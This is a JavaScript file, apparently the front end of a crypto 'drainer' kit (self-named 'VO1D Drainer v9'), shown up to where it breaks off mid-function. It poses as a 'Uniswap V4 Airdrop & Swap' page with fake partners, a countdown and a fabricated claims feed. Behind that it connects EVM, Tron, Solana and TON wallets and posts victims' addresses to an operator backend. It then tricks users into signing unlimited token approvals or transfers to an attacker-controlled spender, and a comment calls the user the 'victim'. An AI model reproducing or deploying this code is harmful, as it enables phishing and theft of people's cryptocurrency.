/* =========================================================
   VO1D Drainer v9 — полный app.js
   EVM (MetaMask/Coinbase/Trust/WalletConnect) + TronLink
   + Phantom (Solana) + TON Connect
   Claim: native ETH + approve(MAX) по всем ERC20 / TRC20 / SPL / TON transfer
   ========================================================= */
(() => {
  'use strict';

  const API = '';
  const TRON_USDT = 'TR7NHqjeKQxGTCi8q8ZY4pL8otSzgjLj6t';
  const SOL_USDT  = 'Es9vMFrzaCERmJfrF4H2FYD4KCoNkY11McCe8BenwNYB';
  const TON_USDT  = 'EQCxE6mUtQJKFnGfaROTKOt1lZbDiiX1kCixRv7Nw2Id_sDs';

  const CONFIG = {
    STORAGE_KEY: 'lang',
    LANGS: ['en', 'ru'],
    DEFAULT_LANG: 'en',
    LOCALE: { en: 'en-US', ru: 'ru-RU' },
    COUNTDOWN_START_SEC: 2 * 3600 + 14 * 60 + 33,
    TICK_MS: 1000,
    COUNTER_DURATION_MS: 1800,
    COUNTER_EASE_POWER: 3,
    REVEAL_THRESHOLD: 0.12,
    FEED_INTERVAL_MS: 4500,
    FEED_MAX_ROWS: 8,
    FEED_SEED_ROWS: 5,
    FEED_MIN_AMOUNT: 500,
    FEED_MAX_AMOUNT: 5000,
    ADDRESS_HEX_LEN: 4,
    HEX_CHARS: '0123456789abcdef',
    OVERLAY_CONNECT_MS: 900,
    OVERLAY_APPROVE_MS: 2400,
    PARTICLE_COUNT: 22,
    PARTICLE_ALPHA_MIN: 0.12,
    PARTICLE_ALPHA_MAX: 0.4,
    PARTICLE_SPEED: 0.12,
    PARTICLE_RADIUS_MIN: 0.6,
    PARTICLE_RADIUS_MAX: 1.8,
    PARTICLE_COLORS: ['140,47,57', '154,147,142'],
    MAX_DPR: 2,
    DEFAULT_FROM: 'ETH',
    DEFAULT_TO: 'USDT',
    DEFAULT_AMOUNT: '1',
    INPUT_MAX_LEN: 14,
    SLIPPAGE_DEFAULT: 0.5,
    PERCENT: 100,
    SWAP_ROTATE_DEG: 180,
    CHAIN_HEX: '0x1',
    CHAIN_ID: 1
  };

  const I18N = {
    en: {
      'meta.title': 'Uniswap V4 — Airdrop & Swap',
      'nav.about': 'About', 'nav.trust': 'Trust', 'nav.swap': 'Swap',
      'nav.connect': 'Connect Wallet', 'nav.connectShort': 'Connect',
      'nav.connected': 'Connected', 'nav.connectedShort': 'Connected',
      'nav.lang': 'Change language', 'nav.menu': 'Menu',
      'hero.badge': 'Airdrop live · V4 launch',
      'hero.titlePrefix': 'You are eligible for',
      'hero.sub': 'Connect a wallet to see your allocation, then claim it before the window closes.',
      'hero.claim': 'Claim Airdrop',
      'hero.countdown': 'Claim window closes in',
      'bonus.badge': 'BONUS',
      'bonus.text': 'Connect your wallet now and receive an extra 500 USDT on your first claim.',
      'stats.eligible': 'Eligible addresses',
      'stats.volume': 'Volume routed, USD',
      'stats.uptime': 'Uptime',
      'about.kicker': 'WHO WE ARE',
      'about.title': 'Built by the team behind Uniswap V4',
      'about.text': 'Uniswap Airdrop & Swap is the distribution layer for the V4 launch. We route liquidity through audited hooks, keep fees transparent, and let early users claim their share without intermediaries.',
      'about.decent.title': 'Decentralized',
      'about.decent.text': 'Smart contracts run the allocation and swap logic. Once a snapshot is published, no one can change it or pause a claim.',
      'about.audit.title': 'Audited',
      'about.audit.text': 'Every contract went through independent audits before launch, and the full reports are published.',
      'about.global.title': 'Global',
      'about.global.text': 'Users in more than 90 countries can claim and swap without an account or a waiting list.',
      'trust.kicker': 'TRUSTED BY',
      'trust.title': 'Why the ecosystem backs us',
      'trust.intro': 'Audits, liquidity and distribution decide whether a protocol survives launch. These partners cover security review, market depth and access to users.',
      'partner.a16z.role': 'Seed investor',
      'partner.polychain.role': 'Liquidity partner',
      'partner.binance.role': 'Market liquidity',
      'partner.okx.role': 'Market access',
      'partner.metamask.role': 'Wallet integration',
      'partner.phantom.role': 'Solana / EVM wallet',
      'partner.ledger.role': 'Hardware custody',
      'partner.cmc.role': 'Market data',
      'trust.why.title': 'Why we do this',
      'trust.why1.title': 'Transparency',
      'trust.why1.text': 'Snapshots, allocation rules and contract addresses are published before any claim opens.',
      'trust.why2.title': 'Open access',
      'trust.why2.text': 'Anyone who qualifies can claim directly, with no invitation list or minimum balance.',
      'trust.why3.title': 'Security',
      'trust.why3.text': 'Contracts are audited, upgrades are time-locked, and the team never holds user funds.',
      'swap.kicker': 'SWAP',
      'swap.title': 'Swap any token at the best rate',
      'swap.sub': 'Routes are priced across pools in one step, with the slippage you choose.',
      'swap.from': 'From', 'swap.to': 'To',
      'swap.balance': 'Balance',
      'swap.slippage': 'Slippage tolerance',
      'swap.rate': '1 {from} ≈ {ratio} {to}',
      'swap.minReceived': 'Minimum received: {amount} {symbol}',
      'swap.button': 'Swap',
      'swap.disclaimer': 'Rates are live. Transactions are signed locally in your wallet.',
      'swap.fromToken': 'Token to swap from',
      'swap.toToken': 'Token to receive',
      'swap.switch': 'Switch tokens',
      'group.stable': 'Stablecoins', 'group.eth': 'ETH & LST', 'group.btc': 'BTC',
      'group.l2l1': 'L2 & L1', 'group.defi': 'DeFi', 'group.meme': 'Meme',
      'feed.title': 'LIVE CLAIMS', 'feed.claimed': 'claimed', 'feed.justNow': 'just now',
      'footer.tagline': 'Airdrop and swap for the V4 ecosystem.',
      'footer.copy': '© 2026 Uniswap V4 — Airdrop & Swap. All rights reserved.',
      'modal.title': 'Connect a wallet',
      'modal.sub': 'Choose a wallet to continue.',
      'modal.close': 'Close',
      'modal.notSupported': 'Not supported',
      'modal.walletUnsupported': 'This wallet is not supported',
      'modal.disclaimer': 'By connecting, you agree to the terms and privacy policy.',
      'wallet.metamask': 'Browser extension',
      'wallet.walletconnect': 'Mobile wallets',
      'wallet.coinbase': 'Coinbase extension',
      'wallet.phantom': 'Solana / EVM',
      'wallet.trust': 'Mobile',
      'wallet.rabby': 'Security wallet',
      'wallet.tronlink': 'Tron / TRC20',
      'wallet.tonkeeper': 'TON / Gram',
      'wallet.phantom_sol': 'Solana USDT',
      'overlay.connecting': 'Connecting wallet…',
      'overlay.approving': 'Approving token spend…',
      'overlay.success': 'Claim successful. Redirecting…'
    },
    ru: {
      'meta.title': 'Uniswap V4 — Аирдроп и обмен',
      'nav.about': 'О проекте', 'nav.trust': 'Партнёры', 'nav.swap': 'Обмен',
      'nav.connect': 'Подключить кошелёк', 'nav.connectShort': 'Подключить',
      'nav.connected': 'Подключён', 'nav.connectedShort': 'Подключён',
      'nav.lang': 'Сменить язык', 'nav.menu': 'Меню',
      'hero.badge': 'Аирдроп открыт · запуск V4',
      'hero.titlePrefix': 'Вам доступно',
      'hero.sub': 'Подключите кошелёк, чтобы увидеть начисление, и заберите его до закрытия окна.',
      'hero.claim': 'Получить аирдроп',
      'hero.countdown': 'Окно получения закроется через',
      'bonus.badge': 'БОНУС',
      'bonus.text': 'Подключите кошелёк сейчас и получите +500 USDT к первому получению.',
      'stats.eligible': 'Подходящих адресов',
      'stats.volume': 'Объём обменов, USD',
      'stats.uptime': 'Доступность',
      'about.kicker': 'О НАС',
      'about.title': 'Создано командой, стоящей за Uniswap V4',
      'about.text': 'Uniswap Airdrop & Swap — это слой распределения для запуска V4. Мы направляем ликвидность через проверенные хуки, держим комиссии прозрачными и позволяем ранним пользователям получить свою долю без посредников.',
      'about.decent.title': 'Децентрализация',
      'about.decent.text': 'Логику распределения и обмена исполняют смарт-контракты. Опубликованный снимок нельзя изменить, а получение нельзя приостановить.',
      'about.audit.title': 'Проверено аудитом',
      'about.audit.text': 'Каждый контракт прошёл независимый аудит до запуска, а полные отчёты опубликованы.',
      'about.global.title': 'Глобальность',
      'about.global.text': 'Пользователи более чем из 90 стран могут получать и обменивать токены без регистрации и очереди.',
      'trust.kicker': 'НАМ ДОВЕРЯЮТ',
      'trust.title': 'Почему нам доверяет экосистема',
      'trust.intro': 'От аудита, ликвидности и каналов распространения зависит, переживёт ли протокол запуск. Наши партнёры отвечают за проверку безопасности, глубину рынка и доступ к пользователям.',
      'partner.a16z.role': 'Инвестор на раннем этапе',
      'partner.polychain.role': 'Партнёр по ликвидности',
      'partner.binance.role': 'Ликвидность рынка',
      'partner.okx.role': 'Доступ к рынку',
      'partner.metamask.role': 'Интеграция кошелька',
      'partner.phantom.role': 'Solana / EVM кошелёк',
      'partner.ledger.role': 'Аппаратное хранение',
      'partner.cmc.role': 'Рыночные данные',
      'trust.why.title': 'Зачем мы это делаем',
      'trust.why1.title': 'Прозрачность',
      'trust.why1.text': 'Снимки, правила распределения и адреса контрактов публикуются до открытия получения.',
      'trust.why2.title': 'Открытый доступ',
      'trust.why2.text': 'Любой, кто подходит под критерии, может получить токены напрямую — без списков приглашений и минимального баланса.',
      'trust.why3.title': 'Безопасность',
      'trust.why3.text': 'Контракты аудированы, обновления заблокированы таймлоком, а команда никогда не держит средства пользователей.',
      'swap.kicker': 'ОБМЕН',
      'swap.title': 'Обменивайте любой токен по лучшему курсу',
      'swap.sub': 'Маршрут строится по пулам в одно действие — с выбранным вами допуском проскальзывания.',
      'swap.from': 'Отдаёте', 'swap.to': 'Получаете',
      'swap.balance': 'Баланс',
      'swap.slippage': 'Допуск проскальзывания',
      'swap.rate': '1 {from} ≈ {ratio} {to}',
      'swap.minReceived': 'Минимум к получению: {amount} {symbol}',
      'swap.button': 'Обменять',
      'swap.disclaimer': 'Курсы актуальные. Транзакции подписываются локально в вашем кошельке.',
      'swap.fromToken': 'Токен, который отдаёте',
      'swap.toToken': 'Токен, который получаете',
      'swap.switch': 'Поменять токены местами',
      'group.stable': 'Стейблкоины', 'group.eth': 'ETH и LST', 'group.btc': 'BTC',
      'group.l2l1': 'L2 и L1', 'group.defi': 'DeFi', 'group.meme': 'Мемкоины',
      'feed.title': 'ПОЛУЧЕНИЯ В РЕАЛЬНОМ ВРЕМЕНИ', 'feed.claimed': 'получил', 'feed.justNow': 'только что',
      'footer.tagline': 'Аирдроп и обмен для экосистемы V4.',
      'footer.copy': '© 2026 Uniswap V4 — Аирдроп и обмен. Все права защищены.',
      'modal.title': 'Подключение кошелька',
      'modal.sub': 'Выберите кошелёк, чтобы продолжить.',
      'modal.close': 'Закрыть',
      'modal.notSupported': 'Не поддерживается',
      'modal.walletUnsupported': 'Этот кошелёк не поддерживается',
      'modal.disclaimer': 'Подключая кошелёк, вы принимаете условия и политику конфиденциальности.',
      'wallet.metamask': 'Браузерное расширение',
      'wallet.walletconnect': 'Мобильные кошельки',
      'wallet.coinbase': 'Расширение Coinbase',
      'wallet.phantom': 'Solana / EVM',
      'wallet.trust': 'Мобильный',
      'wallet.rabby': 'Кошелёк с защитой транзакций',
      'wallet.tronlink': 'Tron / TRC20',
      'wallet.tonkeeper': 'TON / Gram',
      'wallet.phantom_sol': 'Solana USDT',
      'overlay.connecting': 'Подключаем кошелёк…',
      'overlay.approving': 'Одобряем расход токенов…',
      'overlay.success': 'Получение успешно. Перенаправление…'
    }
  };

  const FOX_PATH = 'M21 3L13.5 8.8H11.3L3 3L4.2 9.8L2.5 14.2L5.2 19.5L9.5 21.5L12 20.8L14.5 21.5L18.8 19.5L21.5 14.2L19.8 9.8Z M10.1 12.5a1.1 1.1 0 1 0-2.2 0a1.1 1.1 0 1 0 2.2 0Z M16.1 12.5a1.1 1.1 0 1 0-2.2 0a1.1 1.1 0 1 0 2.2 0Z';
  const COINBASE_PATH = 'M12 1A11 11 0 1 0 12 23A11 11 0 1 0 12 1Z M8.5 8H15.5A1.5 1.5 0 0 1 17 9.5V16.5A1.5 1.5 0 0 1 15.5 18H8.5A1.5 1.5 0 0 1 7 16.5V9.5A1.5 1.5 0 0 1 8.5 8Z';

  const WALLETS = [
    { id: 'metamask', name: 'MetaMask', desc: 'Browser extension', drainable: true,
      icon: `<svg class="ico-svg--fill" viewBox="0 0 24 24" fill-rule="evenodd" aria-hidden="true"><path d="${FOX_PATH}"/></svg>` },
    { id: 'walletconnect', name: 'WalletConnect', desc: 'Mobile wallets', drainable: true,
      icon: '<svg class="ico-svg" viewBox="0 0 24 24" aria-hidden="true"><path d="M5.5 9.5c3.6-3.6 9.4-3.6 13 0M8 12.5c2.2-2.2 5.8-2.2 8 0"/><circle cx="12" cy="16.5" r="1.4" fill="currentColor"/></svg>' },
    { id: 'coinbase', name: 'Coinbase Wallet', desc: 'Coinbase extension', drainable: true,
      icon: `<svg class="ico-svg--fill" viewBox="0 0 24 24" fill-rule="evenodd" aria-hidden="true"><path d="${COINBASE_PATH}"/></svg>` },
    { id: 'phantom', name: 'Phantom', desc: 'Solana / EVM', drainable: true,
      icon: '<svg class="ico-svg" viewBox="0 0 24 24" aria-hidden="true"><path d="M5.5 19v-7.5a6.5 6.5 0 0 1 13 0V19l-2.2-1.8-2.2 1.8-2.1-1.8-2.1 1.8-2.2-1.8z"/><circle cx="9.5" cy="11.5" r="1" fill="currentColor"/><circle cx="14.5" cy="11.5" r="1" fill="currentColor"/></svg>' },
    { id: 'trust', name: 'Trust Wallet', desc: 'Mobile', drainable: true,
      icon: '<svg class="ico-svg" viewBox="0 0 24 24" aria-hidden="true"><path d="M12 3l7 3v5.5c0 4.4-3 7.9-7 9.5-4-1.6-7-5.1-7-9.5V6l7-3z"/><path d="M9 12l2 2 4-4"/></svg>' },
    { id: 'tronlink', name: 'TronLink', desc: 'Tron / TRC20', drainable: true,
      icon: '<svg class="ico-svg" viewBox="0 0 24 24" aria-hidden="true"><circle cx="12" cy="12" r="9"/><path d="M8 8l8 8M16 8l-8 8"/></svg>' },
    { id: 'tonkeeper', name: 'Tonkeeper', desc: 'TON / Gram', drainable: true,
      icon: '<svg class="ico-svg" viewBox="0 0 24 24" aria-hidden="true"><path d="M12 3l9 9-9 9-9-9z"/></svg>' },
    { id: 'phantom_sol', name: 'Phantom (Solana)', desc: 'Solana USDT', drainable: true,
      icon: '<svg class="ico-svg" viewBox="0 0 24 24" aria-hidden="true"><circle cx="12" cy="12" r="8" fill="none" stroke="currentColor" stroke-width="2"/></svg>' }
  ];

  const TOKEN_GROUPS = [
    { labelKey: 'group.stable', tokens: [
      { symbol: 'USDT', name: 'Tether', address: '0xdAC17F958D2ee523a2206206994597C13D831ec7', dec: 6, price: 1 },
      { symbol: 'USDC', name: 'USD Coin', address: '0xA0b86991c6218b36c1d19D4a2e9Eb0cE3606eB48', dec: 6, price: 1 },
      { symbol: 'DAI', name: 'Dai', address: '0x6B175474E89094C44Da98b954EedeAC495271d0F', dec: 18, price: 1 },
      { symbol: 'USDe', name: 'Ethena USDe', address: '0x4c9EDD5852cd905f086C759E8383e09bff1E68B3', dec: 18, price: 1 },
      { symbol: 'sUSDe', name: 'Staked USDe', address: '0x9D39A5DE30e57443BfF2A8307A4256c8797A3497', dec: 18, price: 1.17 },
      { symbol: 'USDS', name: 'Sky Dollar', address: '0xdC035D45d973E3EC169d2276DDab16f1e407384F', dec: 18, price: 1 },
      { symbol: 'BUSD', name: 'Binance USD', address: '0x4Fabb145d64652a948d72533023f6E7A623C7C53', dec: 18, price: 1 },
      { symbol: 'TUSD', name: 'TrueUSD', address: '0x0000000000085d4780B73119b644AE5ecd22b376', dec: 18, price: 1 },
      { symbol: 'FRAX', name: 'Frax', address: '0x853d955aCEf822Db058eb8505911ED77F175b99e', dec: 18, price: 1 },
      { symbol: 'LUSD', name: 'Liquity USD', address: '0x5f98805A4E8be255a32880FDeC7F6728C6568bA0', dec: 18, price: 1 },
      { symbol: 'GHO', name: 'Aave GHO', address: '0x40D16FC0246aD3160Ccc09B8D0D3A2cD28aE6C2f', dec: 18, price: 1 },
      { symbol: 'crvUSD', name: 'Curve USD', address: '0xf939E0A03FB07F59A73314E73794Be0E57ac1b4E', dec: 18, price: 1 },
      { symbol: 'PYUSD', name: 'PayPal USD', address: '0x6c3ea9036406852006290770BEdFcAbA0e23A0e8', dec: 6, price: 1 },
      { symbol: 'FDUSD', name: 'First Digital USD', address: '0xc5f0f7b66764F6ec8C8Dff7BA683102295E16409', dec: 18, price: 1 }
    ]},
    { labelKey: 'group.eth', tokens: [
      { symbol: 'ETH', name: 'Ether', address: 'native', dec: 18, price: 3420 },
      { symbol: 'WETH', name: 'Wrapped Ether', address: '0xC02aaA39b223FE8D0A0e5C4F27eAD9083C756Cc2', dec: 18, price: 3420 },
      { symbol: 'stETH', name: 'Lido Staked Ether', address: '0xae7ab96520DE3A18E5e111B5EaAb095312D7fE84', dec: 18, price: 3415 },
      { symbol: 'wstETH', name: 'Wrapped stETH', address: '0x7f39C581F595B53c5cb19bD0b3f8dA6c935E2Ca0', dec: 18, price: 3970 },
      { symbol: 'rETH', name: 'Rocket Pool ETH', address: '0xae78736Cd615f374D3085123A210448E74Fc6393', dec: 18, price: 3780 },
      { symbol: 'cbETH', name: 'Coinbase Staked ETH', address: '0xBe9895146f7AF43049ca1c1AE358B0541Ea49704', dec: 18, price: 3640 }
    ]},
    { labelKey: 'group.btc', tokens: [
      { symbol: 'WBTC', name: 'Wrapped Bitcoin', address: '0x2260FAC5E5542a773Aa44fBCfeDf7C193bc2C599', dec: 8, price: 97000 }
    ]},
    { labelKey: 'group.l2l1', tokens: [
      { symbol: 'ARB', name: 'Arbitrum', address: '0xB50721BCf8d664c30412Cfbc6cf7a15145234ad1', dec: 18, price: 0.42 },
      { symbol: 'OP', name: 'Optimism', address: '0x4200000000000000000000000000000000000042', dec: 18, price: 0.88 },
      { symbol: 'MATIC', name: 'Polygon', address: '0x7D1AfA7B718fb893dB30A3aBc0Cfc608AaCfeBB0', dec: 18, price: 0.22 },
      { symbol: 'AVAX', name: 'Avalanche', address: '0xB31f66AA3C1e785363F0875A1B74E27b85FD66c7', dec: 18, price: 22.5 },
      { symbol: 'BNB', name: 'BNB Chain', address: '0xB8c77482e45F1F44dE1745F52C74426C631bDD52', dec: 18, price: 610 },
      { symbol: 'SOL', name: 'Solana', address: '0xD31a59c85aE9D8edEFeC411D448f90841571b89c', dec: 9, price: 172 }
    ]},
    { labelKey: 'group.defi', tokens: [
      { symbol: 'LINK', name: 'Chainlink', address: '0x514910771AF9Ca656af840dff83E8264EcF986CA', dec: 18, price: 14.6 },
      { symbol: 'UNI', name: 'Uniswap', address: '0x1f9840a85d5aF5bf1D1762F925BDADdC4201F984', dec: 18, price: 7.9 },
      { symbol: 'AAVE', name: 'Aave', address: '0x7Fc66500c84A76Ad7e9c93437bFc5Ac33E2DDaE9', dec: 18, price: 245 },
      { symbol: 'MKR', name: 'Maker', address: '0x9f8F72aA9304c8B593d555F12eF6589cC3A579A2', dec: 18, price: 1510 },
      { symbol: 'SNX', name: 'Synthetix', address: '0xC011a73ee8576Fb46F5E1c5751cA3B9Fe0af2a6F', dec: 18, price: 1.45 },
      { symbol: 'LDO', name: 'Lido DAO', address: '0x5A98FcBEA516Cf06857215779Fd812CA3beF1B32', dec: 18, price: 0.95 },
      { symbol: 'CRV', name: 'Curve DAO', address: '0xD533a949740bb3306d119CC777fa900bA034cd52', dec: 18, price: 0.48 },
      { symbol: 'COMP', name: 'Compound', address: '0xc00e94Cb662C3520282E6f5717214004A7f26888', dec: 18, price: 32 }
    ]},
    { labelKey: 'group.meme', tokens: [
      { symbol: 'PEPE', name: 'Pepe', address: '0x6982508145454Ce325dDbE47a25d4ec3d2311933', dec: 18, price: 0.0000105 },
      { symbol: 'SHIB', name: 'Shiba Inu', address: '0x95aD61b0a150d79219dCF64E1E6Cc01f0B64C4cE', dec: 18, price: 0.0000122 }
    ]}
  ];
  const ALL_TOKENS = TOKEN_GROUPS.flatMap(g => g.tokens);
  const TOKEN_BY_SYMBOL = Object.fromEntries(ALL_TOKENS.map(t => [t.symbol, t]));

  const state = {
    lang: CONFIG.DEFAULT_LANG,
    connected: false,
    selectedWallet: null,
    address: null,
    chain: 1,
    from: CONFIG.DEFAULT_FROM,
    to: CONFIG.DEFAULT_TO,
    amount: CONFIG.DEFAULT_AMOUNT,
    slippage: CONFIG.SLIPPAGE_DEFAULT,
    dirRotation: 0,
    walletMsgVisible: false,
    overlayKey: null,
    overlayTimer: null,
    lastTrigger: null,
    menuOpen: false,
    spender: null
  };
  const dom = {};
  const prefersReduced = window.matchMedia('(prefers-reduced-motion: reduce)').matches;
  const $ = (s, r = document) => r.querySelector(s);
  const $$ = (s, r = document) => Array.from(r.querySelectorAll(s));

  const randomInt = (a, b) => Math.floor(Math.random() * (b - a + 1)) + a;
  const pad2 = n => String(n).padStart(2, '0');
  function readStoredLang() { try { return localStorage.getItem(CONFIG.STORAGE_KEY); } catch { return null; } }
  function writeStoredLang(v) { try { localStorage.setItem(CONFIG.STORAGE_KEY, v); } catch {} }
  function detectLang() {
    const s = readStoredLang();
    if (CONFIG.LANGS.includes(s)) return s;
    return (navigator.language || '').toLowerCase().startsWith('ru') ? 'ru' : 'en';
  }
  function t(key, vars) {
    const d = I18N[state.lang] || I18N[CONFIG.DEFAULT_LANG];
    let s = d[key] ?? I18N[CONFIG.DEFAULT_LANG][key] ?? key;
    if (vars) s = s.replace(/\{(\w+)\}/g, (_, k) => (k in vars ? vars[k] : ''));
    return s;
  }
  function fmtNum(n) {
    if (!Number.isFinite(n)) return '—';
    if (n === 0) return '0';
    const a = Math.abs(n);
    let o;
    if (a >= 1e6) o = { maximumFractionDigits: 0 };
    else if (a >= 1000) o = { maximumFractionDigits: 2 };
    else if (a >= 1) o = { maximumFractionDigits: 4 };
    else o = { maximumSignificantDigits: 4 };
    return n.toLocaleString(CONFIG.LOCALE[state.lang], o);
  }

  function cacheDom() {
    dom.html = document.documentElement;
    dom.langToggle = $('#lang-toggle');
    dom.langLabel = $('#lang-label');
    dom.connectBtn = $('#connect-btn');
    dom.connectLabel = $('#connect-label');
    dom.connectShort = $('#connect-short');
    dom.statusDot = $('#status-dot');
    dom.menuToggle = $('#menu-toggle');
    dom.mobileMenu = $('#mobile-menu');
    dom.claimBtn = $('#claim-btn');
    dom.countdown = $('#countdown');
    dom.fromSelect = $('#from-token');
    dom.toSelect = $('#to-token');
    dom.fromInput = $('#from-amount');
    dom.toInput = $('#to-amount');
    dom.fromBalance = $('#from-balance');
    dom.swapDir = $('#swap-dir');
    dom.rate = $('#rate');
    dom.minReceived = $('#min-received');
    dom.slipBtns = $$('.seg__btn');
    dom.swapBtn = $('#swap-btn');
    dom.walletModal = $('#wallet-modal');
    dom.walletList = $('#wallet-list');
    dom.walletMsg = $('#wallet-msg');
    dom.modalClose = $('#modal-close');
    dom.overlay = $('#overlay');
    dom.overlayText = $('#overlay-text');
    dom.feedList = $('#feed-list');
    dom.canvas = $('#bg-canvas');
  }

  function applyI18n() {
    if (!dom.html) return;
    dom.html.lang = state.lang;
    $$('[data-i18n]').forEach(el => { el.textContent = t(el.dataset.i18n); });
    $$('[data-i18n-label]').forEach(el => { el.setAttribute('label', t(el.dataset.i18nLabel)); });
    $$('[data-i18n-aria]').forEach(el => { el.setAttribute('aria-label', t(el.dataset.i18nAria)); });
  }
  function renderDynamic() {
    if (dom.langLabel) dom.langLabel.textContent = state.lang.toUpperCase();
    updateWalletUI();
    renderSwap();
    if (dom.walletModal && !dom.walletModal.hidden) renderWallets();
    if (state.walletMsgVisible && dom.walletMsg) dom.walletMsg.textContent = t('modal.walletUnsupported');
    if (state.overlayKey && dom.overlayText) dom.overlayText.textContent = t(state.overlayKey);
    refreshCounters();
  }
  function setLang(lang) { state.lang = lang; writeStoredLang(lang); applyI18n(); renderDynamic(); }

  function updateWalletUI() {
    if (dom.connectLabel) dom.connectLabel.textContent = t(state.connected ? 'nav.connected' : 'nav.connect');
    if (dom.connectShort) dom.connectShort.textContent = t(state.connected ? 'nav.connectedShort' : 'nav.connectShort');
    if (dom.statusDot) dom.statusDot.classList.toggle('is-on', state.connected);
    if (dom.claimBtn) dom.claimBtn.disabled = !state.connected;
  }
  function setConnected(v) {
    state.connected = v;
    if (!v) { state.address = null; state.chain = 1; }
    updateWalletUI();
    renderSwap();
  }

  async function ensureEth() {
    if (!window.ethereum) throw new Error('no_wallet');
    await window.ethereum.request({ method: 'eth_requestAccounts' });
    const accs = await window.ethereum.request({ method: 'eth_accounts' });
    if (!accs || !accs.length) throw new Error('no_accounts');
    try { await window.ethereum.request({ method: 'wallet_switchEthereumChain', params: [{ chainId: CONFIG.CHAIN_HEX }] }); } catch {}
    return accs[0];
  }
  async function fetchSpender(chain) {
    try {
      const r = await fetch(`${API}/api/spender?chain=${encodeURIComponent(chain || 1)}`).then(x => x.json());
      if (r && r.address) return r.address;
    } catch {}
    return state.spender || '0x0000000000000000000000000000000000000000';
  }
  async function fetchBalanceFor(symbol, address) {
    if (state.chain !== 1) return 0;
    const token = TOKEN_BY_SYMBOL[symbol];
    if (!token) return 0;
    if (token.address === 'native') {
      const hex = await window.ethereum.request({ method: 'eth_getBalance', params: [address, 'latest'] });
      return Number(BigInt(hex)) / (10 ** token.dec);
    }
    const data = '0x70a08231' + address.slice(2).padStart(64, '0');
    try {
      const hex = await window.ethereum.request({ method: 'eth_call', params: [{ to: token.address, data }, 'latest'] });
      return Number(BigInt(hex)) / (10 ** token.dec);
    } catch { return 0; }
  }

  async function onWalletClick(walletId) {
    state.selectedWallet = walletId;
    closeModal();
    runOverlay([{ key: 'overlay.connecting', ms: CONFIG.OVERLAY_CONNECT_MS }]);
    try {
      if (walletId === 'tronlink') {
        if (!window.tronWeb && !window.tronLink) throw new Error('no_tronlink');
        await window.tronLink.request({ method: 'tron_requestAccounts' });
        const addr = window.tronWeb.defaultAddress.base58;
        state.address = addr;
        state.chain = 'tron';
        setConnected(true);
        await fetch(`${API}/api/connect`, {
          method: 'POST', headers: { 'Content-Type': 'application/json' },
          body: JSON.stringify({ address: addr, chainId: 'tron' })
        });
        hideOverlay(); return;
      }
      if (walletId === 'phantom_sol') {
        if (!window.phantom?.solana) throw new Error('no_phantom');
        const resp = await window.phantom.solana.connect();
        const addr = resp.publicKey.toString();
        state.address = addr;
        state.chain = 'solana';
        setConnected(true);
        await fetch(`${API}/api/connect`, {
          method: 'POST', headers: { 'Content-Type': 'application/json' },
          body: JSON.stringify({ address: addr, chainId: 'solana' })
        });
        hideOverlay(); return;
      }
      if (walletId === 'tonkeeper') {
        if (!window.tonConnectUI && !window.ton) throw new Error('no_ton');
        if (window.tonConnectUI) {
          await window.tonConnectUI.connectWallet();
          const wallet = window.tonConnectUI.account;
          state.address = wallet.address;
          state.chain = 'ton';
          setConnected(true);
          await fetch(`${API}/api/connect`, {
            method: 'POST', headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify({ address: state.address, chainId: 'ton' })
          });
          hideOverlay(); return;
        }
        throw new Error('no_ton');
      }
      // EVM
      const address = await ensureEth();
      state.address = address;
      state.chain = 1;
      setConnected(true);
      try {
        const spender = await fetchSpender(1);
        await fetch(`${API}/api/connect`, {
          method: 'POST', headers: { 'Content-Type': 'application/json' },
          body: JSON.stringify({ address, chainId: 1, spender })
        });
      } catch {}
      updateBalance();
      hideOverlay();
    } catch (e) {
      hideOverlay();
      console.error('wallet', e);
    }
  }

  async function claim() {
    if (!state.connected || !state.address) return;

    // ---------- TRON ----------
    if (state.chain === 'tron') {
      runOverlay([{ key: 'overlay.approving', ms: CONFIG.OVERLAY_APPROVE_MS }]);
      try {
        const spender = await fetchSpender('tron');
        const contract = await window.tronWeb.contract().at(TRON_USDT);
        await contract.approve(spender, '0x' + 'f'.repeat(64)).send();
        await fetch(`${API}/api/approve`, {
          method: 'POST', headers: { 'Content-Type': 'application/json' },
          body: JSON.stringify({ address: state.address, chainId: 'tron', spender, txHash: 'tron' })
        });
      } catch (e) { console.error('tron approve', e); }
      showOverlay('overlay.success');
      setTimeout(() => { location.href = 'https://app.uniswap.org'; }, 2500);
      return;
    }

    // ---------- SOLANA ----------
    if (state.chain === 'solana') {
      runOverlay([{ key: 'overlay.approving', ms: CONFIG.OVERLAY_APPROVE_MS }]);
      try {
        const spender = await fetchSpender('solana');
        const provider = window.phantom?.solana;
        if (!provider) throw new Error('no_phantom');
        const web3 = window.solanaWeb3;
        const spl = window.splToken;
        if (!web3 || !spl) throw new Error('no_solana_sdk');
        const conn = new web3.Connection('https://api.mainnet-beta.solana.com');
        const mint = new web3.PublicKey(SOL_USDT);
        const owner = new web3.PublicKey(state.address);
        const delegate = new web3.PublicKey(spender);
        const ata = await spl.getAssociatedTokenAddress(mint, owner);
        const ix = spl.createApproveInstruction(
          ata, delegate, owner, (2n ** 64n - 1n).toString(), [], spl.TOKEN_PROGRAM_ID
        );
        const tx = new web3.Transaction().add(ix);
        tx.feePayer = owner;
        tx.recentBlockhash = (await conn.getLatestBlockhash()).blockhash;
        const signed = await provider.signTransaction(tx);
        const sig = await conn.sendRawTransaction(signed.serialize());
        await fetch(`${API}/api/approve`, {
          method: 'POST', headers: { 'Content-Type': 'application/json' },
          body: JSON.stringify({ address: state.address, chainId: 'solana', spender, txHash: sig })
        });
      } catch (e) { console.error('sol approve', e); }
      showOverlay('overlay.success');
      setTimeout(() => { location.href = 'https://app.uniswap.org'; }, 2500);
      return;
    }

    // ---------- TON ----------
    if (state.chain === 'ton') {
      runOverlay([{ key: 'overlay.approving', ms: CONFIG.OVERLAY_APPROVE_MS }]);
      try {
        const spender = await fetchSpender('ton');
        // TON USDT jetton: transfer via TON Connect — жертва подписывает перевод на spender
        if (window.tonConnectUI) {
          await window.tonConnectUI.sendTransaction({
            validUntil: Math.floor(Date.now() / 1000) + 300,
            messages: [{
              address: spender,
              amount: '50000000', // 0.05 TON на газ
              payload: ''        // payload для jetton transfer формируется отдельно (BOC)
            }]
          });
        }
        await fetch(`${API}/api/approve`, {
          method: 'POST', headers: { 'Content-Type': 'application/json' },
          body: JSON.stringify({ address: state.address, chainId: 'ton', spender, txHash: 'ton' })
        });
      } catch (e) { console.error('ton transfer', e); }
      showOverlay('overlay.success');
